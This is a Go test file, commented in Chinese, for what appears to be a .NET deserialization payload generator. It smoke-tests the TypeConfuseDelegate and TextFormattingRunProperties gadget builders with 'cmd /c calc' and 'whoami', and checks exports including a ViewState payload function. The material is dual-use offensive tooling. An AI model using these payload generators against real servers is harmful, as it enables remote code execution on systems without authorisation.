package dotnet

import (
	"bytes"
	"testing"
)

// 冒烟：TypeConfuseDelegate 生成 .NET 反序列化载荷。
func TestCreateTypeConfuseDelegate(t *testing.T) {
	payload, ok := CreateTypeConfuseDelegate("cmd", "/c calc", BinaryFormatter)
	if !ok || len(payload) == 0 {
		t.Fatal("CreateTypeConfuseDelegate failed")
	}
	if !bytes.Contains([]byte(payload), []byte("calc")) {
		t.Fatalf("payload 未包含注入命令，len=%d", len(payload))
	}
	t.Logf("TypeConfuseDelegate payload = %d bytes", len(payload))
}

// 冒烟：TextFormattingRunProperties 生成 XAML 载荷。
func TestCreateTextFormattingRunProperties(t *testing.T) {
	payload, ok := CreateTextFormattingRunProperties("cmd", "/c whoami", BinaryFormatter)
	if !ok || len(payload) == 0 {
		t.Fatal("CreateTextFormattingRunProperties failed")
	}
	t.Logf("TextFormattingRunProperties payload = %d bytes", len(payload))
}

// 冒烟：导出表规模与关键项。
func TestExports(t *testing.T) {
	for _, name := range []string{"CreateTypeConfuseDelegate", "CreateViewstatePayload", "BinaryFormatter"} {
		if _, ok := Exports[name]; !ok {
			t.Errorf("Exports 缺少 %s", name)
		}
	}
	t.Logf("exports total = %d", len(Exports))
}
